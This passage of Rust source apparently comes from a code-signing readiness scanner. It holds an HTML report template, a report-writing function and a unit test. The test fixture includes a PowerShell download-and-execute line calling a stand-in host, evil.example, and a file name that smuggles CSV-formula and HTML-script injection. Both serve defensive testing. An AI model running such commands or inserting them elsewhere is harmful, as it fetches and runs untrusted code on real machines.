  --ink: oklch(0.225 0.03 267);
  --muted: oklch(0.45 0.025 267);
  --border: oklch(0.893 0.01 267);
  --night: oklch(0.175 0.022 267);
  --night-ink: oklch(0.92 0.01 267);
  --brand: oklch(0.7 0.18 50);
  --ok: oklch(0.425 0.1 152); --ok-bg: oklch(0.96 0.03 155); --ok-line: oklch(0.83 0.07 152);
  --warn: oklch(0.45 0.09 90); --warn-bg: oklch(0.967 0.05 98); --warn-line: oklch(0.83 0.11 95);
  --bad: oklch(0.48 0.18 18); --bad-bg: oklch(0.965 0.017 12); --bad-line: oklch(0.84 0.07 14);
  --font-sans: "IBM Plex Sans", "Segoe UI", system-ui, -apple-system, sans-serif;
  --font-mono: "IBM Plex Mono", ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
}}
* {{ box-sizing: border-box; }}
body {{ margin: 0; background: var(--canvas); color: var(--ink); font-family: var(--font-sans); font-size: 14px; line-height: 1.5; }}
header {{ background: var(--night); color: var(--night-ink); padding: 24px 32px; border-bottom: 3px solid var(--brand); }}
header .eyebrow {{ font-size: 12px; text-transform: uppercase; letter-spacing: 0.08em; color: var(--brand); font-weight: 600; }}
header h1 {{ margin: 4px 0 6px; font-size: 24px; font-weight: 600; color: #fff; }}
header .sub {{ font-size: 13px; color: oklch(0.78 0.015 267); font-family: var(--font-mono); }}
main {{ max-width: 1360px; margin: 0 auto; padding: 24px 32px 48px; }}
.notice {{ background: var(--surface); border: 1px solid var(--border); border-left: 4px solid var(--brand); border-radius: 6px; padding: 12px 16px; margin-bottom: 20px; font-size: 13px; color: var(--muted); }}
.notice strong {{ color: var(--ink); }}
.kpis {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(175px, 1fr)); gap: 14px; margin-bottom: 20px; }}
.kpi {{ background: var(--surface); border: 1px solid var(--border); border-radius: 8px; padding: 16px; }}
.kpi .label {{ font-size: 12px; color: var(--muted); font-weight: 500; }}
.kpi .num {{ font-size: 28px; font-weight: 600; margin-top: 4px; font-variant-numeric: tabular-nums; }}
.kpi .hint {{ font-size: 12px; color: var(--muted); margin-top: 2px; }}
.kpi.ok .num {{ color: var(--ok); }}
.kpi.warn .num {{ color: var(--warn); }}
.kpi.bad .num {{ color: var(--bad); }}
.panel {{ background: var(--surface); border: 1px solid var(--border); border-radius: 8px; padding: 18px 20px; margin-bottom: 20px; }}
.panel h2 {{ margin: 0 0 12px; font-size: 16px; font-weight: 600; }}
.bar {{ display: flex; height: 14px; border-radius: 99px; overflow: hidden; background: oklch(0.92 0.01 267); margin-bottom: 10px; }}
.seg.ok {{ background: var(--ok); }}
.seg.warn {{ background: var(--brand); }}
.seg.unsigned {{ background: oklch(0.6 0.05 260); }}
.seg.bad {{ background: var(--bad); }}
.legend {{ display: flex; flex-wrap: wrap; gap: 16px; font-size: 12px; color: var(--muted); }}
.legend i {{ display: inline-block; width: 10px; height: 10px; border-radius: 2px; margin-right: 6px; vertical-align: middle; }}
table {{ width: 100%; border-collapse: collapse; font-size: 13px; }}
th {{ text-align: left; font-size: 12px; font-weight: 600; color: var(--muted); border-bottom: 1px solid var(--border); padding: 10px 8px; white-space: nowrap; }}
td {{ border-bottom: 1px solid var(--border); padding: 10px 8px; vertical-align: top; }}
tr:last-child td {{ border-bottom: none; }}
.path {{ font-family: var(--font-mono); font-weight: 500; overflow-wrap: anywhere; word-break: normal; min-width: 240px; }}
.hash {{ font-family: var(--font-mono); font-size: 11px; color: var(--muted); margin-top: 2px; }}
.kind {{ font-family: var(--font-mono); font-size: 12px; text-transform: uppercase; color: var(--muted); }}
.badge {{ display: inline-block; padding: 2px 8px; border-radius: 99px; font-size: 12px; font-weight: 500; white-space: nowrap; border: 1px solid transparent; }}
.badge.ok {{ background: var(--ok-bg); color: var(--ok); border-color: var(--ok-line); }}
.badge.warn {{ background: var(--warn-bg); color: var(--warn); border-color: var(--warn-line); }}
.badge.bad {{ background: var(--bad-bg); color: var(--bad); border-color: var(--bad-line); }}
.badge.muted {{ background: oklch(0.95 0.008 267); color: var(--ink); border-color: var(--border); }}
.pill {{ display: inline-block; padding: 1px 6px; border-radius: 4px; background: oklch(0.94 0.015 267); font-family: var(--font-mono); font-size: 11px; margin: 1px 2px 1px 0; }}
.dim {{ color: var(--muted); }}
.meta {{ font-size: 12px; color: var(--muted); margin-bottom: 4px; }}
.err {{ font-size: 12px; color: var(--bad); }}
.findings {{ margin: 0; padding-left: 16px; font-size: 12px; }}
.findings li {{ margin-bottom: 3px; }}
.findings .ln {{ color: var(--muted); font-family: var(--font-mono); font-size: 11px; }}
.findings .more {{ color: var(--muted); list-style: none; margin-left: -16px; }}
code {{ font-family: var(--font-mono); font-size: 12px; }}
footer {{ margin-top: 24px; font-size: 12px; color: var(--muted); }}
</style>
</head>
<body>
<header>
  <div class="eyebrow">Brigalow Signing Control Plane · Backlog Scanner</div>
  <h1>Signing Readiness &amp; Backlog Report</h1>
  <div class="sub">Target: {target} · {total} supported files ({scripts} PowerShell · {macros} Office macros · {programs} programs/installers)</div>
</header>
<main>
  <div class="notice">
    <strong>Honest scope notice:</strong> This report is an offline static inventory produced by <code>brig scan</code>. It helps triage unsigned scripts, legacy Office V1/V2 macro signatures needing upgrade to Office V3 (ASD Essentials <code>PRO-07</code> / Essential Eight ML3), and risky code before uploading to Brigalow. It is <strong>not</strong> a compliance certification or dynamic sandbox verdict; every risky script, Office macro, and program still requires individual human review in Brigalow.
  </div>

  <section class="kpis">
    <div class="kpi ok"><div class="label">Ready (Signed &amp; Clean/Low)</div><div class="num">{ready}</div><div class="hint">{pct_ready}% of backlog</div></div>
    <div class="kpi"><div class="label">Unsigned Files</div><div class="num">{unsigned}</div><div class="hint">Need signing via portal/CI</div></div>
    <div class="kpi warn"><div class="label">Legacy V1/V2 Macros</div><div class="num">{legacy}</div><div class="hint">Upgrade to Office V3</div></div>
    <div class="kpi warn"><div class="label">Human Review Required</div><div class="num">{review}</div><div class="hint">Medium risk, macros &amp; programs</div></div>
    <div class="kpi bad"><div class="label">Blocked (High Risk)</div><div class="num">{blocked}</div><div class="hint">Never auto-queued or signed</div></div>
    <div class="kpi"><div class="label">Unreadable / Fix Needed</div><div class="num">{unreadable}</div><div class="hint">Encoding, locked, or drivers</div></div>
  </section>

  <section class="panel">
    <h2>Signing Posture Distribution</h2>
    <div class="bar">
      <div class="seg ok" style="width:{w_ready:.2}%"></div>
      <div class="seg warn" style="width:{w_upgrade:.2}%"></div>
      <div class="seg unsigned" style="width:{w_needs_work:.2}%"></div>
      <div class="seg bad" style="width:{w_blocked_err:.2}%"></div>
    </div>
    <div class="legend">
      <span><i style="background:var(--ok)"></i>Ready ({seg_ready})</span>
      <span><i style="background:var(--brand)"></i>Legacy V1/V2 upgrade ({seg_upgrade})</span>
      <span><i style="background:oklch(0.6 0.05 260)"></i>Unsigned / review needed ({seg_needs_work})</span>
      <span><i style="background:var(--bad)"></i>Blocked / Unreadable ({seg_blocked_err})</span>
    </div>
  </section>

  <section class="panel">
    <h2>Scanned Inventory ({total} files)</h2>
    <table>
      <thead>
        <tr>
          <th>File &amp; SHA-256</th>
          <th>Type</th>
          <th>Signature Status</th>
          <th>Static Risk</th>
          <th>Recommended Action</th>
          <th>MITRE ATT&amp;CK</th>
          <th>Evidence &amp; Details</th>
        </tr>
      </thead>
      <tbody>
        {rows}
      </tbody>
    </table>
  </section>

  <footer>
    Generated by <code>brig scan</code> (Brigalow v{version}). No private keys were accessed and no signatures were created during scanning.
  </footer>
</main>
</body>
</html>
"#,
        target = escape_html(&report.target),
        total = s.total,
        scripts = s.scripts,
        macros = s.macros,
        programs = s.programs,
        ready = s.ready,
        pct_ready = pct_ready_int,
        unsigned = s.unsigned,
        legacy = s.legacy_v1_v2,
        review = s.review,
        blocked = s.blocked,
        unreadable = s.unreadable,
        w_ready = pct(seg_ready),
        w_upgrade = pct(seg_upgrade),
        w_needs_work = pct(seg_needs_work),
        w_blocked_err = pct(seg_blocked_err),
        seg_ready = seg_ready,
        seg_upgrade = seg_upgrade,
        seg_needs_work = seg_needs_work,
        seg_blocked_err = seg_blocked_err,
        rows = rows,
        version = env!("CARGO_PKG_VERSION"),
    )
}

pub async fn run(args: &[OsString]) -> Result<(), String> {
    if args.len() == 1 && (args[0] == "--help" || args[0] == "-h") {
        println!("{SCAN_USAGE}");
        return Ok(());
    }
    let parsed = parse_args(args)?;
    let mut report = scan_path(&parsed.target, parsed.max_files)?;
    if let Some(cfg) = &parsed.submit {
        submit_eligible(&mut report, cfg).await?;
    }
    let rendered = match parsed.format {
        OutputFormat::Table => render_table(&report),
        OutputFormat::Json => render_json(&report),
        OutputFormat::Csv => render_csv(&report),
        OutputFormat::Sarif => render_sarif(&report),
        OutputFormat::Html => render_html(&report),
    };
    if let Some(path) = &parsed.output {
        let mut opts = fs::OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        let mut file = opts
            .open(path)
            .map_err(|_| "cannot create --output file (existing files are never overwritten)")?;
        file.write_all(rendered.as_bytes())
            .and_then(|_| file.sync_all())
            .map_err(|_| "cannot write --output file")?;
        eprintln!(
            "Wrote {} report ({} files scanned) to {}",
            match parsed.format {
                OutputFormat::Table => "table",
                OutputFormat::Json => "JSON",
                OutputFormat::Csv => "CSV",
                OutputFormat::Sarif => "SARIF",
                OutputFormat::Html => "HTML",
            },
            report.summary.total,
            path.display()
        );
    } else {
        print!("{rendered}");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scans_mixed_backlog_skips_symlinks_and_renders_all_formats_safely() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();

        // 1. Clean read-only PowerShell script (unsigned -> Sign)
        fs::write(
            root.join("Get-Health.ps1"),
            "Get-Service | Select-Object Name, Status\r\n",
        )
        .unwrap();

        // 2. Medium-risk PowerShell script (unsigned -> Review)
        fs::write(
            root.join("Deploy-Remote.ps1"),
            "Invoke-Command -ComputerName app01 { Restart-Service Spooler }\r\n",
        )
        .unwrap();

        // 3. High-risk PowerShell script (blocked -> never submittable!)
        fs::write(
            root.join("=Danger<script>.ps1"),
            "$w = New-Object Net.WebClient\r\nInvoke-Expression ($w.DownloadString('https://evil.example/x.ps1'))\r\n",
        )
        .unwrap();

        // 4. Non-supported file (ignored)
        fs::write(root.join("README.txt"), "ignore me").unwrap();

        // 5. Symlink to a PowerShell script (must be skipped!)
        #[cfg(unix)]
        std::os::unix::fs::symlink(root.join("Get-Health.ps1"), root.join("link.ps1")).unwrap();

        let report = scan_path(root, 100).unwrap();
        assert_eq!(report.summary.total, 3);
        assert_eq!(report.summary.scripts, 3);
        assert_eq!(report.summary.blocked, 1);
        assert_eq!(report.summary.review, 1);
        #[cfg(unix)]
        assert_eq!(report.summary.skipped_symlinks, 1);

        let high = report
            .files
            .iter()
            .find(|f| f.path == "=Danger<script>.ps1")
            .unwrap();
        assert_eq!(high.action, ActionNeeded::Block);
        assert!(!high.submittable());
        assert!(high.techniques.contains(&"T1105"));

        // Verify CSV neutralizes formula injection on leading '='.
        let csv = render_csv(&report);
        assert!(csv.contains("'=Danger<script>.ps1"));

        // Verify HTML escapes '<script>' properly.
        let html = render_html(&report);
        assert!(!html.contains("=Danger<script>.ps1"));
        assert!(html.contains("=Danger&lt;script&gt;.ps1"));

        // Verify SARIF v2.1.0 is valid JSON with expected schema & results.
        let sarif: serde_json::Value = serde_json::from_str(&render_sarif(&report)).unwrap();
        assert_eq!(sarif["version"], "2.1.0");
        assert!(sarif["runs"][0]["results"].as_array().unwrap().len() >= 4);

        // Verify JSON output parses cleanly and matches summary counts.
        let json: serde_json::Value = serde_json::from_str(&render_json(&report)).unwrap();
        assert_eq!(json["summary"]["total"], 3);
        assert_eq!(json["summary"]["blocked"], 1);
    }
}
